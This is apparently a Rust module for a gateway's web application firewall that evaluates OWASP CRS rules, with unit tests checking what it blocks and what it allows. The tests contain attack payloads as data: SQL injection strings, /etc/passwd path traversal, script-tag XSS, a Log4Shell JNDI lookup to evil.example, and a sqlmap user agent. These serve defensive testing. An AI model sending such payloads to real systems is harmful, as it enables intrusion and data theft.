//! Embedded web application firewall: OWASP CRS rules evaluated by
//! wafi-modsec (our copy of zentinel-modsec), a pure-Rust ModSecurity engine.
//!
//! Evaluation happens in two places:
//! * request line and headers, before authentication (CRS early blocking),
//!   for every public request;
//! * the request body, after authentication, for completion requests — so
//!   unauthenticated traffic cannot make the gateway parse large bodies.
//!
//! `detect` mode records what would have been blocked without blocking.

use std::net::SocketAddr;
use std::path::PathBuf;

use anyhow::Context;
use http::HeaderMap;
use serde::Deserialize;
use wafi_modsec::ModSecurity;

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum WafMode {
    Off,
    /// Evaluate and record, never block.
    #[default]
    Detect,
    Block,
}

impl WafMode {
    pub fn as_str(self) -> &'static str {
        match self {
            WafMode::Off => "off",
            WafMode::Detect => "detect",
            WafMode::Block => "block",
        }
    }
}

#[derive(Clone, Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WafConfig {
    #[serde(default)]
    pub mode: WafMode,
    /// Rule files in load order (glob patterns allowed), e.g. engine
    /// settings, crs-setup.conf, WaFi tuning, CRS rules.
    pub rules: Vec<PathBuf>,
}

/// A request the rules would reject.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Verdict {
    pub status: u16,
    /// Attack rules that matched (CRS bookkeeping rules omitted).
    pub rules: Vec<String>,
    /// What each rule matched, where its log data says (CRS: `... found
    /// within ARGS:comment: ...`): rule, variable.
    pub variables: Vec<(String, String)>,
}

/// The variable a CRS rule's log data names (`found within ARGS:q:`).
pub fn matched_variable(data: &str) -> Option<String> {
    let rest = &data[data.find("found within ")? + "found within ".len()..];
    // `ARGS:q: value`, `REQUEST_HEADERS:User-Agent: value`, `REQUEST_URI: x`.
    let end = rest.find(": ").unwrap_or(rest.len());
    let variable = rest[..end].trim();
    (!variable.is_empty() && variable.len() <= 200 && !variable.contains(' '))
        .then(|| variable.to_string())
}

pub struct Waf {
    engine: ModSecurity,
    pub mode: WafMode,
}

/// The request line and headers as seen on the wire.
pub struct RequestHead<'a> {
    pub method: &'a str,
    /// Path and query, still percent-encoded.
    pub uri: &'a str,
    pub version: &'a str,
    pub headers: &'a HeaderMap,
    /// HTTP/2 `:authority`. HTTP/2 requests carry no Host header; the rules
    /// expect one, so it is supplied from here when absent.
    pub authority: Option<&'a str>,
    pub peer: SocketAddr,
}

/// Real detections are CRS rules 911100–944999 (requests) and 950100–956999
/// (responses) whose last three digits are at least 100; lower suffixes are
/// paranoia-level markers, 949xxx/959xxx the scoring bookkeeping. The
/// request-body checks of wafi-engine.conf (200002–200016, the ids of
/// modsecurity.conf-recommended) are detections too.
fn attack_rule(id: &str) -> bool {
    id.parse::<u32>().is_ok_and(|n| {
        (((911_000..945_000).contains(&n) || (950_000..957_000).contains(&n)) && n % 1000 >= 100)
            || (200_002..=200_016).contains(&n)
    })
}

impl Waf {
    pub fn load(config: &WafConfig) -> anyhow::Result<Option<Self>> {
        Self::load_with(config, "")
    }

    /// Load the rules with `tuning` (generated SecLang) inserted before the
    /// last rules entry, the CRS rule files.
    pub fn load_with(config: &WafConfig, tuning: &str) -> anyhow::Result<Option<Self>> {
        if config.mode == WafMode::Off {
            return Ok(None);
        }
        let mut directives = String::new();
        for (i, path) in config.rules.iter().enumerate() {
            if i + 1 == config.rules.len() {
                directives.push_str(tuning);
                directives.push('\n');
            }
            let text = path.to_str().context("rule paths must be UTF-8")?;
            anyhow::ensure!(!text.contains('"'), "rule path contains a quote");
            directives.push_str(&format!("Include \"{text}\"\n"));
        }
        let engine = ModSecurity::from_string(&directives)
            .map_err(|e| anyhow::anyhow!("loading WAF rules: {e}"))?;
        anyhow::ensure!(engine.rule_count() > 0, "WAF rule set is empty");
        tracing::info!(
            rules = engine.rule_count(),
            mode = config.mode.as_str(),
            "WAF loaded"
        );
        let waf = Self {
            engine,
            mode: config.mode,
        };
        waf.warm_up();
        Ok(Some(waf))
    }

    /// Exercise the rule set once so lazily compiled patterns are ready
    /// before real traffic arrives.
    fn warm_up(&self) {
        let mut headers = HeaderMap::new();
        headers.insert("content-type", "application/json".parse().unwrap());
        headers.insert("user-agent", "wafi-warmup".parse().unwrap());
        let peer = "127.0.0.1:1".parse().unwrap();
        for (uri, body) in [
            ("/v1/models?warm=1", None),
            (
                "/v1/chat/completions",
                Some(&br#"{"model":"m","messages":[{"role":"user","content":"x"}]}"#[..]),
            ),
            ("/v1/other", Some(&br#"{"q":"warm"}"#[..])),
        ] {
            let head = RequestHead {
                method: "POST",
                uri,
                version: "HTTP/1.1",
                headers: &headers,
                authority: None,
                peer,
            };
            let _ = match body {
                Some(body) => self.check_body(&head, body),
                None => self.check_head(&head),
            };
        }
    }

    fn transaction(
        &self,
        head: &RequestHead<'_>,
    ) -> Result<wafi_modsec::engine::Transaction, String> {
        let mut tx = self.engine.new_transaction();
        tx.set_client_addr(&head.peer.ip().to_string(), head.peer.port());
        tx.process_uri(head.uri, head.method, head.version)
            .map_err(|e| e.to_string())?;
        for (name, value) in head.headers {
            tx.add_request_header_bytes(name.as_str().as_bytes(), value.as_bytes())
                .map_err(|e| e.to_string())?;
        }
        if !head.headers.contains_key(http::header::HOST)
            && let Some(authority) = head.authority
        {
            tx.add_request_header("Host", authority)
                .map_err(|e| e.to_string())?;
        }
        tx.process_request_headers().map_err(|e| e.to_string())?;
        Ok(tx)
    }

    fn verdict(tx: &wafi_modsec::engine::Transaction) -> Option<Verdict> {
        tx.intervention().map(|i| {
            // Detections log a message with a severity; flow-control rules
            // (skips, setvars) do not.
            let mut rules: Vec<String> = Vec::new();
            let mut variables: Vec<(String, String)> = Vec::new();
            for message in tx.messages() {
                if let (Some(id), Some(_)) = (&message.rule_id, message.severity)
                    && attack_rule(id)
                {
                    if !rules.contains(id) {
                        rules.push(id.clone());
                    }
                    if let Some(variable) = message.data.as_deref().and_then(matched_variable)
                        && !variables.iter().any(|(r, v)| r == id && *v == variable)
                    {
                        variables.push((id.clone(), variable));
                    }
                }
            }
            if rules.is_empty() {
                rules = tx
                    .matched_rules()
                    .iter()
                    .filter(|id| attack_rule(id))
                    .cloned()
                    .collect();
            }
            Verdict {
                status: if i.status >= 400 { i.status } else { 403 },
                rules,
                variables,
            }
        })
    }

    /// Phase 1 only: request line and headers (a body follows later).
    pub fn check_head(&self, head: &RequestHead<'_>) -> Option<Verdict> {
        match self.transaction(head) {
            Ok(tx) => Self::verdict(&tx),
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate request headers");
                None
            }
        }
    }

    /// Response phases (3 and 4) for a request that was allowed: the request
    /// is replayed through phases 1 and 2 first so CRS state is initialised.
    pub fn check_response(
        &self,
        head: &RequestHead<'_>,
        request_body: &[u8],
        status: u16,
        headers: &HeaderMap,
        body: &[u8],
    ) -> Option<Verdict> {
        let result = self.transaction(head).and_then(|mut tx| {
            tx.append_request_body(request_body)
                .map_err(|e| e.to_string())?;
            tx.process_request_body().map_err(|e| e.to_string())?;
            if Self::verdict(&tx).is_some() {
                // Already judged on the way in.
                return Ok(None);
            }
            tx.set_response_status(status, head.version);
            for (name, value) in headers {
                tx.add_response_header_bytes(name.as_str().as_bytes(), value.as_bytes())
                    .map_err(|e| e.to_string())?;
            }
            tx.process_response_headers().map_err(|e| e.to_string())?;
            if let Some(v) = Self::verdict(&tx) {
                return Ok(Some(v));
            }
            tx.append_response_body(body).map_err(|e| e.to_string())?;
            tx.process_response_body().map_err(|e| e.to_string())?;
            Ok(Self::verdict(&tx))
        });
        match result {
            Ok(verdict) => verdict,
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate a response");
                None
            }
        }
    }

    /// Phases 1 and 2 with the complete request body.
    pub fn check_body(&self, head: &RequestHead<'_>, body: &[u8]) -> Option<Verdict> {
        let result = self.transaction(head).and_then(|mut tx| {
            if let Some(v) = Self::verdict(&tx) {
                return Ok(Some(v));
            }
            tx.append_request_body(body).map_err(|e| e.to_string())?;
            tx.process_request_body().map_err(|e| e.to_string())?;
            Ok(Self::verdict(&tx))
        });
        match result {
            Ok(verdict) => verdict,
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate request body");
                None
            }
        }
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn crs_log_data_names_the_variable() {
        assert_eq!(
            super::matched_variable("Matched Data: 1' OR '1'='1 found within ARGS:q: 1' OR '1'='1"),
            Some("ARGS:q".into())
        );
        assert_eq!(
            super::matched_variable(
                "Matched Data: curl found within REQUEST_HEADERS:User-Agent: curl/8"
            ),
            Some("REQUEST_HEADERS:User-Agent".into())
        );
        assert_eq!(super::matched_variable("no variable here"), None);
    }

    use super::*;

    fn repo_root() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
    }

    pub fn test_waf() -> Waf {
        let root = repo_root();
        Waf::load(&WafConfig {
            mode: WafMode::Block,
            rules: vec![
                root.join("deploy/gateway/waf/wafi-engine.conf"),
                root.join("third_party/coreruleset/crs-setup.conf.example"),
                root.join("deploy/gateway/waf/wafi-before-crs.conf"),
                root.join("third_party/coreruleset/rules/*.conf"),
            ],
        })
        .unwrap()
        .unwrap()
    }

    fn head<'a>(method: &'a str, uri: &'a str, headers: &'a HeaderMap) -> RequestHead<'a> {
        RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
        }
    }

    fn headers(pairs: &[(&'static str, &str)]) -> HeaderMap {
        let mut h = HeaderMap::new();
        h.insert("host", "wafi.example".parse().unwrap());
        h.insert("accept", "*/*".parse().unwrap());
        h.insert("user-agent", "OpenAI/Python 1.99".parse().unwrap());
        for (k, v) in pairs {
            h.insert(*k, v.parse().unwrap());
        }
        h
    }

    #[test]
    fn prompts_with_code_are_allowed() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let body = br#"{"model":"m","messages":[{"role":"user","content":"Fix: SELECT * FROM users WHERE id=1 OR 1=1; <script>alert(1)</script>; cat /etc/passwd; ${jndi:ldap://x}"}]}"#;
        assert_eq!(
            waf.check_body(&head("POST", "/v1/chat/completions", &h), body),
            None
        );
        assert_eq!(
            waf.check_head(&head("GET", "/v1/models", &headers(&[]))),
            None
        );
    }

    #[test]
    fn attacks_in_headers_and_uri_are_blocked() {
        let waf = test_waf();
        let cases = [
            (
                "GET",
                "/v1/models?id=1%27%20OR%20%271%27=%271",
                headers(&[]),
            ),
            ("GET", "/v1/models/../../etc/passwd", headers(&[])),
            (
                "GET",
                "/v1/models",
                headers(&[("user-agent", "${jndi:ldap://evil.example/a}")]),
            ),
            (
                "GET",
                "/v1/models",
                headers(&[("user-agent", "sqlmap/1.7")]),
            ),
            (
                "GET",
                "/v1/models",
                headers(&[("referer", "<script>alert(1)</script>")]),
            ),
            ("PUT", "/v1/models", headers(&[])),
        ];
        for (method, uri, h) in &cases {
            let verdict = waf.check_body(&head(method, uri, h), b"");
            assert!(verdict.is_some(), "not blocked: {method} {uri} {h:?}");
        }
    }

    #[test]
    fn http2_authority_stands_in_for_the_host_header() {
        let waf = test_waf();
        let mut h = headers(&[]);
        h.remove("host");
        let mut h2 = head("GET", "/v1/models", &h);
        h2.version = "HTTP/2.0";
        assert!(
            waf.check_body(&h2, b"").is_some(),
            "no Host at all is still suspicious"
        );
        h2.authority = Some("wafi.example");
        assert_eq!(waf.check_body(&h2, b""), None);
    }

    #[test]
    fn phase_one_rules_block_before_the_body_arrives() {
        let waf = test_waf();
        let scanner = headers(&[
            ("user-agent", "sqlmap/1.7"),
            ("content-type", "application/json"),
        ]);
        assert!(
            waf.check_head(&head("POST", "/v1/chat/completions", &scanner))
                .is_some()
        );
        let form = headers(&[("content-type", "application/x-www-form-urlencoded")]);
        assert!(
            waf.check_head(&head("POST", "/v1/chat/completions", &form))
                .is_some()
        );
        // Phase-2 header rules still apply once the body is evaluated.
        let jndi = headers(&[
            ("user-agent", "${jndi:ldap://evil.example/a}"),
            ("content-type", "application/json"),
        ]);
        let body = br#"{"model":"m","messages":[{"role":"user","content":"hi"}]}"#;
        assert!(
            waf.check_body(&head("POST", "/v1/chat/completions", &jndi), body)
                .is_some()
        );
    }

    #[test]
    fn injection_in_json_outside_prompts_is_blocked() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let verdict = waf.check_body(
            &head("POST", "/v1/other", &h),
            br#"{"q":"1' UNION SELECT password FROM users--"}"#,
        );
        let verdict = verdict.expect("blocked");
        assert!(
            verdict.rules.iter().any(|r| r.starts_with("942")),
            "{verdict:?}"
        );
    }
}
